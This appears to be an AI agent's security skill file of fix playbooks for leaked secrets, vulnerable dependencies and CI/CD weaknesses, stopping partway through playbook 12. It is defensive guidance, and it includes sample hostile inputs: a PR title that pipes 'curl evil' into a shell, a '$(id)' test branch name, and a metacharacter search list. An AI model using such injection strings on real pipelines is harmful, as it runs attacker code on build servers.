# Fix playbooks: secrets, dependencies, CI/CD, containers, cloud

**Load when:** a finding in secrets, dependencies, CI/CD, Docker/Kubernetes or cloud config has to be fixed (SKILL phase 10), especially when the developer has no security or cloud background, or when part of the fix happens outside the repo (console, registry, org settings, key rotation).

The other references show *what the secure config looks like* (secrets-management.md §4–7, supply-chain-and-cicd.md §2–9, iac-cloud-containers.md §2–7). This file is *how to get there without an outage and without leaving the hole half-closed*. It does not repeat their snippets; each playbook points to them.

## How to use a playbook

1. Read the finding's playbook to the developer in its own words: start with "In plain words".
2. Do every `[Claude]` step in the repo, following the safe-fix protocol (audit-methodology-and-reporting.md).
3. Emit the **Human-action checklist** (template at the end) for every `[You]` step. Never mark a finding `fixed` on the strength of a `[You]` step until the developer confirms it and you have the "Prove it" evidence. Until then set `action_owner: "user"` and the status by this rule, which applies everywhere in this file (where a playbook below says "Status `open`" it means the case where nothing has been changed yet): nothing changed yet → `open`; the code/config part is written but its test has not passed or a closing human action is outstanding → `fix_pending`; both done → `fixed` (findings-lifecycle.md, "What blocks `fixed`"; "Which run counts as proof" for test runs).
4. Unattended runs: do only repo-local, behavior-preserving `[Claude]` steps; everything else stays `open` with the checklist in the report.
5. **What to read.** A section is 2–4 KB. Read **Fix** and **Prove it** (plus **Ask first** where present) for every finding; read the rest only for critical/high findings or when a `[You]` step exists. In a `full` audit take "Needs a human?" and effort from the index below and open a section only for leaked-secret and CI findings, where the human steps must be exact.
6. **Static test or live check?** Most "Prove it" lines here are live checks (a fork-PR run, `docker run ... id`, a scanner) that Claude often cannot run. Write a static policy test instead (parse the file, assert the dangerous setting is gone; with no parser available, such as YAML with only the Python standard library, a strict line-based check is acceptable: say so in `fix.verification`). If it passed and the playbook has no `[You]` step that changes a setting or rotates something, the finding is `fixed` and the live check becomes a follow-up in `FIX_PLAN.md`. If there is such a `[You]` step, the finding is `fix_pending` until it is ticked.
7. **Rotation** is a closing `[You]` step only when disclosure is certain (the value is in the repo, an image, a log, or a route returned it to callers with no credential or to any logged-in user of a multi-tenant or open-sign-up service). A deployment-file literal that looks like a placeholder still counts: ask whether it was ever real (playbook 1, "Ask first").
8. **Ask first** bullets name a fact the repo cannot show. Collect them into the one up-front question of `fix` mode (SKILL.md); with no answer take the default the bullet names.

**Step tags**
- `[Claude]` = Claude can do it in the repo (edit files, run read-only checks, write tests).
- `[You: <what you need>]` = a person must do it; it needs a console, admin rights or live credentials. Claude gives the exact steps but never performs rotation, console changes or pushes.

**Rules that apply to every playbook**
- Commands are the usual CLI form. Flags and UI paths change: **verify against current docs** before running, and run read-only (`list`/`get`/`describe`) variants first. Anything marked *(verify)* is a known soft spot.
- Placeholders are in `<ANGLE_BRACKETS>`. Never paste a real secret into chat, a ticket, a commit or findings.json (masked by the SKILL.md rule: at most 4 leading and 4 trailing characters, never more than a quarter of the value in total (both ends together), a vendor prefix such as `ghp_` or `sk_live_` counts towards the leading 4, and values under 16 characters get type and length only).
- Probe (`curl`, `nc`, `nmap`, `openssl s_client`) only systems the developer owns and has authorized.
- The safe order is always: **add the new safe thing → move users onto it → watch → remove the old unsafe thing**. Removing first is how fixes cause outages; never removing is how they stay unfixed.
- Effort (same scale in every file of this skill): **S** = an hour or a few, one place; **M** = about a day, several files or a staged change; **L** = days to weeks: a migration, a design change or coordination with other teams. Breakage risk is rated the same way.

## Index

| # | Class | Needs a human? | Effort / breakage |
|---|---|---|---|
| 1 | Leaked secret in code or git history | Yes: rotate | M / M |
| 2 | Secret baked into Docker image layers or build args | Yes: rotate, registry | M / S |
| 3 | Secrets in CI logs or exposed to fork/PR builds | Yes: rotate, CI settings | M / S |
| 4 | Hard-coded fallback secrets and default credentials | Yes: set real value | S / M |
| 5 | Vulnerable dependency, patch exists | Rarely | S–L / S–L |
| 6 | Vulnerable dependency, no patch | Approval | M / M |
| 7 | End-of-life runtime, framework or base image | Planning | L / L |
| 8 | Missing lockfile / unpinned versions | No | S / S |
| 9 | Malicious or typosquatted package, dependency confusion | Yes if installed | S–L / S |
| 10 | CI runs untrusted PR code with secrets | Settings | M / M |
| 11 | CI script injection through untrusted fields | No | S / S |
| 12 | Unpinned actions, orbs, images, `curl \| bash` | No | S / S |
| 13 | Over-privileged CI token, long-lived cloud keys in CI → OIDC | Yes: cloud IAM | M / M |
| 14 | Missing branch protection / required reviews | Yes: repo admin | S / S |
| 15 | Dockerfile: root user, unpinned/EOL base, bloated image | No | S–M / M |
| 16 | Kubernetes: privileged pods, cluster-admin, tokens, NetworkPolicy, secrets, limits | Cluster admin | M–L / M–L |
| 17 | Public object storage with private data | Yes | S / M |
| 18 | Database or admin port open to the internet | Yes | M / M |
| 19 | Over-broad IAM (wildcards, Owner/Editor/Contributor) | Yes | L / L |
| 20 | Unauthenticated function URLs / API gateways | Yes | S–M / M |
| 21 | Missing encryption at rest / in transit, old TLS | Yes | S–L / M |
| 22 | Exposed Terraform state / tfvars | Yes: rotate | M / M |
| 23 | Missing audit logging and alerting | Yes | S / S |
| 24 | Debug/admin/actuator endpoints exposed at the edge | Maybe | S / S |
| 25 | Dangling DNS record, subdomain takeover | Yes: DNS zone | S–M / S |
| 26 | Directory listing, backups and leftover files in the web root | Yes: check the running server; rotate if secrets were reachable | S / S |

---

## Secrets

### 1. Leaked secret in code or git history
- **In plain words**: a password or API key was saved in the code. Everyone who can read the repo (now or ever, including old clones, forks and CI caches) can use it as if they were your app. For a public repo assume bots copied it within minutes.
- **Ask first**: was this value ever real (used in production, staging or a shared account), and is the repo public or was it ever? No answer: treat it as real and leaked, so rotation is a closing action.
- **Fix** (order matters; background in secrets-management.md §5):
  1. `[Claude]` Identify what the secret is, where it is (all files, all branches, history: `gitleaks git --redact`), when it was first committed (`git log -S'<first 4 chars…>' --all --format='%h %ad %an' --date=iso | tail -1`; avoid putting the full value in shell history), and whether the repo is or ever was public.
  2. `[Claude]` Find consumers: grep the repo, CI variables referenced in workflows, IaC, Helm values and docs for the variable name. List every service, job and person that uses this credential.
  3. `[You: provider admin]` **Create a new credential** (do not delete the old one yet unless it is being abused). AWS: `aws iam create-access-key --user-name <USER>`. GCP: `gcloud iam service-accounts keys create`. Azure: `az ad app credential reset --id <APP_ID> --append`; storage accounts have two keys for this purpose (`az storage account keys renew --key secondary`). DB: create a second user or `ALTER USER … PASSWORD`. SaaS (Stripe, Slack, GitHub PAT, etc.): "roll"/"regenerate" in the dashboard.
  4. `[You: secret store / deploy rights]` Put the new value in a secret manager or CI/deploy secret (`aws secretsmanager put-secret-value`, `gcloud secrets versions add`, `az keyvault secret set`, `gh secret set <NAME>`, GitLab CI/CD variable masked + protected), then deploy every consumer from step 2.
  5. `[Claude]` Change the code to read the secret from the environment or secret manager and fail on startup if it is missing (pattern: secrets-management.md §4). Remove the literal. Add the file pattern to `.gitignore` and `git rm --cached` any tracked secret file.
  6. `[You: provider admin]` **Revoke the old credential** once the new one is confirmed in use: AWS `aws iam update-access-key --status Inactive` (wait, then `delete-access-key`); GCP `gcloud iam service-accounts keys disable` then `delete`; others: revoke in the dashboard.
  7. `[You: repo/org admin]` Turn on push protection so it cannot recur: GitHub → Settings → Code security → Secret scanning + Push protection; GitLab → secret push protection (Ultimate tier). `[Claude]` Add a pre-commit hook and CI scan gate (secrets-management.md §7).
  8. Optional and last. `[You: repo admin + team coordination]` Purge history with `git filter-repo` (commands in secrets-management.md §5 step 3). It rewrites every commit ID, breaks open PRs and needs everyone to re-clone. Skip it if the secret is revoked and has no other sensitive content.
- **Fixes that look right but aren't**: deleting it in a new commit (still in history); making the repo private (existing copies remain); `.gitignore` after the fact (does not untrack or remove history); base64 or "encrypting" with a key that is also in the repo (reversible); purging history without rotating (the secret still works); rotating but leaving the old key active "just in case"; moving the literal into `.env` and committing `.env`.
- **Roll out without breaking production**: new credential → deploy all consumers → confirm the old one has gone quiet (AWS: `aws iam get-access-key-last-used --access-key-id <OLD_ID>`; DB: connection log by user; SaaS: key "last used" column) → deactivate (reversible) → wait one full business cycle including batch jobs → delete. If abuse is active, skip the wait: revoke now and accept the outage.
- **Was it exploited?**: check usage between first-commit time and revocation. AWS: `aws cloudtrail lookup-events --lookup-attributes AttributeKey=AccessKeyId,AttributeValue=<OLD_ID>` (management events, last 90 days; older needs the trail's S3 logs). GCP: Logs Explorer, filter `protoPayload.authenticationInfo.serviceAccountKeyName` for the key ID. Azure: Entra sign-in logs for the service principal + Activity Log. GitHub: org audit log, token last-used. Also: provider secret-scanning alerts or emails, billing spikes, new users/keys/instances you did not create. **Stop and escalate** on unknown IPs, unknown regions, IAM changes or data reads you cannot explain.
- **Prove it**: re-scan working tree is clean (`gitleaks dir --redact`); app starts with the injected secret and refuses to start without it (test); the old credential is rejected (`aws sts get-caller-identity` with the old key returns an error; run by the developer). Record in `fix.verification`: "rotated <date> by <who>; old key AKIA…7XQZ inactive <date>; log review <range>: no unknown use; push protection on".
- **If you can't fix it now**: reduce what the key can do (scope down its permissions, IP-restrict it), add an alert on its use, set a rotation date. Status `open` with `action_owner: "user"` until rotated; `deferred` with `due` only if a human commits to a date. A live credential leak is never `accepted_risk` material without a named approver.
- **Effort / risk of breakage**: M / M (S when one service uses the key; L for a shared key used by many teams).

### 2. Secret baked into Docker image layers or build args
- **In plain words**: the secret was used while building the image and is still inside it. Anyone who can pull the image can read it with one command, even if a later line "deleted" the file.
- **Fix**:
  1. `[You]` Rotate the secret (playbook 1, steps 3–6). The published image cannot be un-published from machines that already pulled it.
  2. `[Claude]` Replace `ARG`/`ENV`/`COPY .env`/`COPY .npmrc` with a BuildKit secret mount (`RUN --mount=type=secret,id=<ID> …`, built with `docker build --secret id=<ID>,src=<FILE>` or `env=<VAR>`); see secrets-management.md §4 and iac-cloud-containers.md §2. Runtime secrets are injected when the container starts, not at build.
  3. `[Claude]` Add `.dockerignore` for `.env*`, `.git`, `.npmrc`, `*.pem`, `*.tfvars`, `*.tfstate`.
  4. `[You: registry write access]` Rebuild, push, redeploy, then delete the affected tags/digests from the registry and CI build cache.
- **Fixes that look right but aren't**: `RUN rm secret` in a later layer (earlier layer still holds it); `--squash` alone without rotating; a multi-stage build where the secret is copied into the final stage; `ARG` instead of `ENV` (build args show in `docker history`, and in build provenance attestations with `mode=max`; the default `mode=min` leaves build-arg values out); a private registry (everyone with pull access, plus every node, has it).
- **Roll out without breaking production**: ship the new image first, confirm it runs, then rotate and delete old tags. Keep one rollback tag that was built the clean way, not an old leaky one.
- **Was it exploited?**: registry pull/download logs for the affected tags (Docker Hub/ECR/GAR/ACR/GHCR access logs: availability varies, verify), then the usage checks in playbook 1. Public image = assume copied.
- **Prove it**: `docker history --no-trunc <IMAGE>` shows no secret; `trivy image --scanners secret <IMAGE>` (or `trufflehog docker --image <IMAGE> --no-verification`) is clean on the new digest. Record the new digest, the deleted tags and the rotation date.
- **If you can't fix it now**: make the registry repo private, restrict pull access, rotate anyway. Status `open` / `action_owner: "user"`.
- **Effort / risk of breakage**: M / S.

### 3. Secrets in CI logs, or CI variables exposed to fork/PR builds
- **In plain words**: the build system printed a secret into a log people can read, or it hands secrets to builds started by outsiders' pull requests. Either way a stranger can collect them.
- **Fix**:
  1. `[You]` Rotate every secret that appeared in a log or was reachable by a fork build (playbook 1).
  2. `[You: repo admin]` Delete the logs and artifacts that contain it (`gh run delete <RUN_ID>` or the run's "Delete all logs"; GitLab: erase job log; Jenkins: delete build).
  3. `[Claude]` Remove the cause: no `set -x`/`env`/`printenv`/debug flags around secrets, no secrets on command lines, pass via `env:` to the one step that needs it (secrets-management.md §4, GitHub Actions example).
  4. `[You: CI settings]` Stop sending secrets to untrusted builds. GitHub: Settings → Actions → fork pull request workflows: do not send secrets or write tokens; require approval for outside contributors. GitLab: mark variables **protected** and **masked**, protect the branches, and do not run fork MR pipelines in the parent project without review. CircleCI: "Pass secrets to builds from forked pull requests" off. Azure Pipelines: "Make secrets available to builds of forks" off. Jenkins: see playbook 10.
  5. `[Claude]` Move deploy secrets into a protected environment (GitHub Environments with required reviewers; GitLab protected environments) so only the deploy job on the default branch can read them.
- **Fixes that look right but aren't**: relying on log masking (it misses base64, JSON-escaped, multi-line or split values); deleting the log without rotating; renaming the variable; marking a variable masked but not protected.
- **Roll out without breaking production**: tightening fork settings can break legitimate contributor builds that needed a secret. Split the pipeline: an unprivileged build/test job for PRs, a privileged job only after merge.
- **Was it exploited?**: CI run history for runs triggered by unknown users or forks, workflow-file changes in PRs, re-runs of old jobs, log download events in the org audit log *(verify what your plan records)*; then provider usage logs (playbook 1).
- **Prove it**: open a PR from a fork (or a test account without write access) that prints `${#MY_SECRET}`; the length must be 0 or the job must wait for approval. Record the run URL.
- **If you can't fix it now**: require manual approval for all outside-contributor runs; make the leaked credential read-only. Status `open`.
- **Effort / risk of breakage**: M / S.

### 4. Hard-coded fallback secrets and default credentials
- **In plain words**: the code says "use the real secret, or `changeme` if it is missing". If the setting is ever missing in production, the app silently runs on a value every attacker can read in the source, and they can forge logins or tokens. Default passwords (`admin/admin`, `postgres/postgres`) are the same problem.
- **Fix**:
  1. `[Claude]` Remove the fallback; fail at startup with a clear error when the variable is missing or equals a known placeholder (secrets-management.md §4). Keep convenience defaults only behind an explicit dev/test switch that cannot be on in production.
  2. `[Claude]` Add a test: app refuses to boot without the secret. Update `.env.example`, compose files and README with placeholder names, not values. In a compose file write `${VAR:?set VAR in .env}`: compose then stops when the value is missing or empty, while `${VAR:-changeme}` is the same fallback again and a plain `${VAR}` becomes an empty text with only a warning.
  3. `[You: deploy/config access]` Confirm every environment (prod, staging, workers, cron, preview apps) has a real, unique, random value set (`openssl rand -base64 32`), and change any vendor default password on databases, brokers, admin consoles and dashboards.
  4. `[You]` If production was actually running on the fallback, treat it as leaked: rotate (playbook 1) and invalidate sessions/tokens signed with it.
- **Fixes that look right but aren't**: a "stronger" hard-coded default; logging a warning and continuing; the same secret in every environment; changing the default in code but not the running database.
- **Roll out without breaking production**: step 3 before step 1 reaches production. Deploy to staging first: a missing variable now stops the app at boot, which is the intent, but should be found there.
- **Was it exploited?**: can you tell which value production used? Check config history and startup logs. If the fallback was live: look for tokens/sessions that validate against the default, admin logins from unknown IPs, default-account logins in DB/console logs.
- **Prove it**: the boot-failure test passes; grep for the fallback pattern is clean; default login is rejected against a local or owned test instance. Record the test name in `fix.test`.
- **If you can't fix it now**: block the affected login/admin surface at the network edge, alert on default-account logins. `deferred` with `due`.
- **Effort / risk of breakage**: S / M (an environment missing the variable will stop booting).

---

## Dependencies

### 5. Vulnerable dependency, patch exists
- **In plain words**: a library you use has a published flaw and a fixed version. Attackers read the same advisories and scan for apps still on the old version.
- **Fix**:
  1. `[Claude]` Find who pulls it in and whether it is direct or transitive: `npm ls <pkg>` / `npm explain <pkg>`, `yarn why`, `pnpm why`, `pipdeptree -r -p <pkg>`, `mvn dependency:tree -Dincludes=<group>:<artifact>`, `gradle dependencyInsight --dependency <pkg>`, `go mod why -m <module>`, `cargo tree -i <crate>`, `composer why <pkg>`, `dotnet list package --include-transitive --vulnerable`.
  2. `[Claude]` Take the **smallest version jump that contains the fix**: patch, else minor, else major. Read the advisory's "fixed in" list (many projects backport to older release lines) and the changelog between your version and the target.
  3. `[Claude]` Direct dependency: bump it in the manifest and regenerate the lockfile with the package manager (never hand-edit a lockfile). Unattended: patch/minor only; a major upgrade stays `open` with a recommendation (SKILL "Unattended").
  4. `[Claude]` Transitive dependency: first try upgrading the parent. If no parent release carries the fix, force the version:

     | Ecosystem | How to force a transitive version |
     |---|---|
     | npm | `"overrides"` in package.json |
     | Yarn | `"resolutions"` in package.json |
     | pnpm | `overrides:` in `pnpm-workspace.yaml` (current pnpm does not read the `pnpm` field of package.json; older pnpm: `"pnpm": { "overrides": … }` in package.json) |
     | pip | constraints file: `pip install -c constraints.txt`; pip-tools `pip-compile --upgrade-package <pkg>`; uv `constraint-dependencies` (or `override-dependencies`) under `[tool.uv]`; Poetry: add it as a direct dependency |
     | Maven | `<dependencyManagement>` entry (or the BOM/version property the parent exposes) |
     | Gradle | `dependencies { constraints { implementation("<g>:<a>:<v>") { because("<advisory>") } } }` |
     | Go | `go get <module>@<version>` then `go mod tidy` (minimum version selection picks it up); `replace` only for forks |
     | Cargo | `cargo update -p <crate> --precise <version>`; `[patch.crates-io]` only for forks |
     | Bundler | `bundle update --conservative <gem>`; or pin it in the Gemfile |
     | Composer | `composer update <vendor/pkg> --with-dependencies`; or require it directly |
     | NuGet | Central Package Management (`Directory.Packages.props`) with `CentralPackageTransitivePinningEnabled`; or a direct `PackageReference` |

  5. `[Claude]` Run the full test suite, then re-scan. Add a comment next to any override saying why and when it can go.
- **Fixes that look right but aren't**: `npm audit fix --force` blindly (it applies major upgrades and can even downgrade); upgrading the manifest but not the lockfile (CI still installs the old one); overriding across a major version the parent was never tested with; ignoring/suppressing the advisory; bumping only the Docker base image while the app's lockfile still pins the library; a WAF rule as the only fix.
- **Roll out without breaking production**: one upgrade per PR for anything beyond patch level; rely on tests plus a staging deploy or canary; keep the previous image for rollback. For majors, read the migration guide and grep for removed APIs first.
- **Was it exploited?**: only relevant if the flaw is reachable and known to be exploited (check CISA KEV and the advisory). Then look at app/WAF logs for the advisory's payload patterns from the disclosure date onward. Evidence of exploitation → escalate.
- **Prove it**: `osv-scanner scan source -r .` or the ecosystem audit no longer lists the advisory; the resolved version in the lockfile is ≥ the fixed version (`npm ls <pkg>` etc.); tests green. Record the before/after versions and scanner output path.
- **If you can't fix it now**: major upgrade needs planning → `deferred` with `due` and a ticket, plus the temporary controls from playbook 6.
- **Effort / risk of breakage**: S / S for patch and minor; M–L / M–L for a major.

### 6. Vulnerable dependency, NO patch
- **In plain words**: a library you use has a known flaw and its maintainers have not released a fix. You cannot upgrade your way out, so you make the flaw unreachable or replace the library.
- **Fix** (work down; record what you did, per findings-lifecycle.md "What to do when something can't be fixed"):
  1. `[Claude]` Reachability: does your code call the vulnerable function with attacker-controlled input? `govulncheck ./...`, osv-scanner call analysis (v2: on by default for Go; `--call-analysis=<lang>` / `--no-call-analysis=<lang>`), or a manual trace. Not reachable → `low`, `mitigated` with the evidence; `false_positive` only when the vulnerable part is not installed or not shipped.
  2. `[Claude]` Turn the vulnerable feature off through the library's own options (e.g. disable DTD/entity processing, a codec, a protocol, a template feature).
  3. `[Claude]` Validate input at your boundary before it reaches the library: size caps, strict type/format allowlist, reject the construct the exploit needs. Test with the published proof-of-concept payload if one exists.
  4. `[Claude]` Look for a maintained fork or a distro/vendor backport; pin it by commit SHA or exact version. Or replace the library, or remove the dependency.
  5. `[You: edge/WAF admin]` Temporary virtual patch at WAF/gateway for the known payload shape. Start in count/log mode, then block.
  6. `[You]` Subscribe to the advisory; set `next_review` (30 days).
- **Fixes that look right but aren't**: a WAF rule as the permanent fix (bypasses appear); switching to an unknown fork without reading its diff; suppressing the scanner alert; "it's only a dev dependency" when the build tool processes untrusted input in CI.
- **Roll out without breaking production**: input filters can reject legitimate traffic; ship them in log-only mode first when the framework allows, check what would have been blocked, then enforce.
- **Was it exploited?**: as playbook 5.
- **Prove it**: a test that sends the exploit-shaped input and gets a rejection; the reachability tool output. Record both in `fix.verification` and the controls in `compensating_controls`.
- **If you can't fix it now**: this playbook *is* that case. Status `no_fix_available` (needs `status_reason`, `compensating_controls`, `next_review`), or `mitigated` when a control fully blocks it.
- **Effort / risk of breakage**: M / M (L if replacing the library).

### 7. End-of-life runtime, framework or base image
- **In plain words**: the language version, framework or OS image you run on no longer gets security fixes. Every new flaw found in it stays open forever, and scanners may stop reporting them.
- **Fix**:
  1. `[Claude]` List what is EOL and until when the next versions are supported (vendor support pages; endoflife.date is a handy index, verify against the vendor). Pick a target that is supported for at least 12 more months, preferably an LTS.
  2. `[Claude]` Update every place the version is declared together: Dockerfile `FROM`, `.nvmrc`/`.python-version`/`.tool-versions`, `engines`/`requires-python`/`<java.version>`/`TargetFramework`, CI matrix, serverless `runtime`, IaC.
  3. `[Claude]` Upgrade one major at a time; run the vendor's migration tool where one exists (framework upgrade guides, codemods, deprecation warnings turned into errors in tests).
  4. `[You: deploy rights]` Roll out through staging and a canary; update managed runtimes (Lambda/Functions/App Service runtime, managed DB engine version, Kubernetes node and control-plane versions).
- **Fixes that look right but aren't**: switching to a `latest` tag (unpredictable, and unpinned); changing only the Dockerfile while CI tests on the old version; rebuilding the EOL image with `apt upgrade` (the runtime itself is still unsupported); buying no extended support but calling it "accepted".
- **Roll out without breaking production**: run CI on old and new versions in a matrix until green; deploy new version to a small share of traffic; keep the old image for rollback; schedule DB engine upgrades in a maintenance window with a tested snapshot restore.
- **Was it exploited?**: not directly knowable. Check whether any advisory for the EOL version is in CISA KEV and reachable; if so treat as playbook 5/6.
- **Prove it**: version output from the built image (`docker run --rm <IMAGE> node --version` etc.), CI matrix green, scanner no longer flags EOL. Record old → new versions.
- **If you can't fix it now**: paid extended support where it exists, isolate the service (no direct internet exposure), tighten input validation, add monitoring. `deferred` with `due`; `accepted_risk` only with a named human approver and expiry.
- **Effort / risk of breakage**: L / L (M / M for a base-image-only bump).

### 8. Missing lockfile / unpinned versions
- **In plain words**: every build downloads "whatever is newest". A bad or hijacked release published tonight is in your product tomorrow without anyone choosing it, and no two builds are the same.
- **Fix**:
  1. `[Claude]` Generate and commit the lockfile with the project's package manager; prefer a mode that does not run install scripts (`npm install --package-lock-only --ignore-scripts`, `uv lock`, `poetry lock`, `pip-compile --generate-hashes`, `cargo generate-lockfile`, `bundle lock`, `composer update --no-install --no-scripts`, `dotnet restore --use-lock-file`, Gradle `--write-locks`). Ask first: resolving contacts the registry.
  2. `[Claude]` Replace `*`, `latest`, open `>=` ranges and git/URL dependencies without a commit with bounded versions. Remove the lockfile from `.gitignore`.
  3. `[Claude]` Make CI install exactly the lockfile: the frozen-install command per ecosystem is in supply-chain-and-cicd.md §3.
  4. `[Claude]` Add Dependabot or Renovate so pinned does not become stale (supply-chain-and-cicd.md §2.3 has a config).
- **Fixes that look right but aren't**: a lockfile that CI ignores (`npm install` instead of `npm ci`); pinning top-level versions with no lockfile (transitives still float); committing a lockfile generated on a different major of the package manager; pinning and never updating.
- **Roll out without breaking production**: the first lockfile freezes today's resolution, which may differ from what production last built. Diff resolved versions against the running artifact if you can (SBOM or `npm ls` from the image) and run the test suite.
- **Was it exploited?**: scan the fresh lockfile for known-malicious versions (`osv-scanner`, MAL- IDs); if one is present go to playbook 9.
- **Prove it**: CI log shows the frozen install succeeding; changing a version in the manifest without updating the lockfile makes CI fail. Record the CI run.
- **If you can't fix it now**: rare. `deferred` with `due`.
- **Effort / risk of breakage**: S / S.

### 9. Malicious or typosquatted package / dependency confusion
- **In plain words**: you installed (or could be tricked into installing) a package written by an attacker: a look-alike name, a hijacked release, or a public package with the same name as your private one. Its code runs on developer laptops and build servers with all their access.
- **Fix, if a malicious version was installed anywhere** (this is an incident; see "When to stop and get a human"):
  1. `[Claude]` Identify the package, version, and the install window from lockfile history (`git log -p -- <lockfile>`). Do not run or install it to "check".
  2. `[You: incident owner]` Treat every machine and CI runner that installed it as compromised: rotate all secrets they could reach (CI secrets, cloud keys, registry/npm/PyPI tokens, SSH keys, `.env` files), re-image or rebuild runners, review recently published artifacts and releases.
  3. `[Claude]` Remove or pin to a known-good version, regenerate the lockfile, add the bad version to a deny rule if the tooling supports it.
- **Fix, to close the door** (snippets in supply-chain-and-cicd.md §2.1–2.3):
  1. `[Claude]` Bind private names to the private registry: npm scope in `.npmrc` (`@<SCOPE>:registry=<URL>`); pip/uv a single index or explicit per-package index (no `--extra-index-url`); NuGet `packageSourceMapping`; Maven/Gradle repository content filters; Go `GOPRIVATE` scoped narrowly.
  2. `[You: registry account]` Register your internal names/scope on the public registry so nobody else can.
  3. `[Claude]` Block install scripts by default (`ignore-scripts=true` in `.npmrc`; pnpm/Yarn/Bun allowlists) and add a release-age cooldown in Renovate/Dependabot or the package manager (npm `min-release-age`, pnpm `minimumReleaseAge`, Renovate `minimumReleaseAge`, Dependabot `cooldown`).
  4. `[Claude]` Correct the typo'd name in the manifest; check each unfamiliar dependency really exists upstream under that name and owner (AI-suggested names are sometimes invented).
- **Fixes that look right but aren't**: uninstalling the package and moving on (its code already ran); relying on `npm audit` (it lists known vulnerabilities, not fresh malware); a private registry that falls back to public for unknown names; checking the README instead of the publisher and version history.
- **Roll out without breaking production**: `ignore-scripts` breaks packages that need a build step (native modules); allowlist those explicitly and test a clean install in CI.
- **Was it exploited?**: if installed, assume yes. Look for outbound connections from CI at install time, new tokens/SSH keys/deploy keys, unexpected package publishes, new workflows or commits you did not make, cloud audit logs for the CI role. Escalate.
- **Prove it**: clean install in CI resolves every internal package from the private registry (lockfile `resolved` URLs); malicious-package scan clean. Record the rotation list and dates.
- **If you can't fix it now**: freeze dependency updates, pin exact known-good versions, restrict CI network egress. Status `open` (compromise) or `mitigated` (prevention gap with scripts blocked).
- **Effort / risk of breakage**: S / S for prevention; L for cleanup after an install.

---

## CI/CD

### 10. CI runs untrusted PR code with secrets
- **In plain words**: anyone on the internet can open a pull request, and your build system runs their code with your deploy keys and a token that can write to the repo. They do not need the PR to be merged.
- **Ask first**: is the repo public, can people outside the team open pull requests from forks, and do fork PRs run workflows without approval (repo Settings → Actions)? No answer: assume yes to all three.
- **Fix** (vulnerable/secure workflows: supply-chain-and-cicd.md §7.2, §7.3, §7.8, §8):
  1. `[Claude]` GitHub: build and test PR code under the plain `pull_request` trigger (no secrets, read-only token). Keep `pull_request_target`/`workflow_run` only for steps that never check out, build or execute PR content (labeling, commenting), with minimal `permissions:`. Treat downloaded artifacts as data.
  2. `[Claude]` Anything that needs secrets (deploy, publish, integration tests against real services) runs after merge or behind a protected environment with required reviewers.
  3. `[You: repo/org admin]` GitHub: require approval before running workflows from outside contributors; default `GITHUB_TOKEN` to read-only.
  4. `[You: CI admin]` GitLab: variables protected + masked, deploy jobs limited to protected branches and protected runners, fork MR pipelines not run in the parent project without review. Jenkins multibranch: fork PR trust set to nobody or write-access users only, Jenkinsfile taken from the trusted target branch, no credentials bound in PR builds, PR builds on throwaway agents. Azure Pipelines: fork builds without secrets and with reduced-scope token; require a team member's comment before building.
  5. `[You]` If such a workflow already existed on a public repo, rotate the secrets it could reach.
- **Fixes that look right but aren't**: an `if: github.actor == …` check (spoofable contexts, bots, re-runs); gating on a label when the code can change after labeling (pin to the reviewed SHA); checking out the PR "only to lint" (linters and install steps execute code); trusting newer platform defaults without checking they apply to your repo type and pins (supply-chain-and-cicd.md §7.9).
- **Roll out without breaking production**: list what the privileged workflow did for PRs (preview deploys, coverage upload, comments) and give each a safe home: a two-stage design (unprivileged build → privileged job that only consumes data) or an after-merge job.
- **Was it exploited?**: CI run history for fork-triggered runs of the privileged workflow, especially from first-time contributors or PRs closed right after; unexpected releases, tags, package publishes, cache entries; org audit log; cloud logs for the CI role.
- **Prove it**: a fork PR that edits the build script to print `${#SECRET_NAME}` and try a write (`gh api` create a label) shows length 0 and a 403. `zizmor .github/workflows/` clean. Record the run URL.
- **If you can't fix it now**: disable the workflow, or require manual approval for all fork runs. `mitigated` with that control stated.
- **Effort / risk of breakage**: M / M.

### 11. CI script injection through untrusted fields
- **In plain words**: the pipeline pastes text an outsider controls (PR title, branch name, commit message, issue comment) straight into a shell command. A title like `"; curl evil | sh #` becomes a command on your build server.
- **Fix**:
  1. `[Claude]` GitHub Actions: never put `${{ github.event.* }}`, `github.head_ref` or other user-controlled expressions inside `run:` or `actions/github-script` source. Assign them to `env:` and use the quoted shell variable (supply-chain-and-cicd.md §7.1).
  2. `[Claude]` Jenkins: use single-quoted `sh '…'` so the shell, not Groovy, expands variables; pass values through `environment {}`/`withEnv`; never interpolate parameters or `env.CHANGE_TITLE`/branch names into double-quoted Groovy strings.
  3. `[Claude]` GitLab and others: quote variables, no `eval`, validate against a strict pattern before use (supply-chain-and-cicd.md §8).
  4. `[Claude]` Add a workflow linter to CI so it stays fixed (GitHub Actions: `zizmor`, `actionlint`). Other CI systems have no equivalent linter for this: follow supply-chain-and-cicd.md §8 for the system in use (Jenkins: single-quoted `sh` with values passed as environment variables, validate parameters with a regex, declarative linter for syntax only; GitLab/Azure/CircleCI: the injection rows there) and prove it with a static test that parses the pipeline file plus one test build with a hostile branch name or parameter.
- **Fixes that look right but aren't**: escaping quotes by hand; filtering "bad characters"; quoting the `${{ }}` expression inside `run:` (the substitution happens before the shell sees quotes); fixing the title but not branch name, author name, or email.
- **Roll out without breaking production**: behavior-preserving; run the workflow once on a test branch with a name containing spaces and quotes.
- **Was it exploited?**: search run history and PR/issue titles, branch names and comments for shell metacharacters (`` ` ``, `$(`, `;`, `|`); check what secrets and token scope those jobs had; rotate if any suspicious run exists.
- **Prove it**: linter clean; a test PR or branch named with `$(id)` shows the literal text in the log, not command output. Record the run.
- **If you can't fix it now**: restrict the trigger to trusted actors and drop the job's secrets and write permissions. `mitigated`.
- **Effort / risk of breakage**: S / S.

### 12. Unpinned third-party actions, orbs, images, `curl | bash`
- **In plain words**: your build runs someone else's code by a nickname ("v4", "latest", a URL) that its owner, or whoever hijacks their account, can point at different code at any time. That code sees your build secrets.
- **Fix** (supply-chain-and-cicd.md §7.4):
  1. `[Claude]` Pin each third-party action to the full 40-character commit SHA from the upstream repo with the version in a trailing comment. Resolve SHAs from the upstream release page or `gh api repos/<OWNER>/<REPO>/git/ref/tags/<TAG>` (annotated tags need a second lookup to the commit); `pinact` or Renovate can do it in bulk.
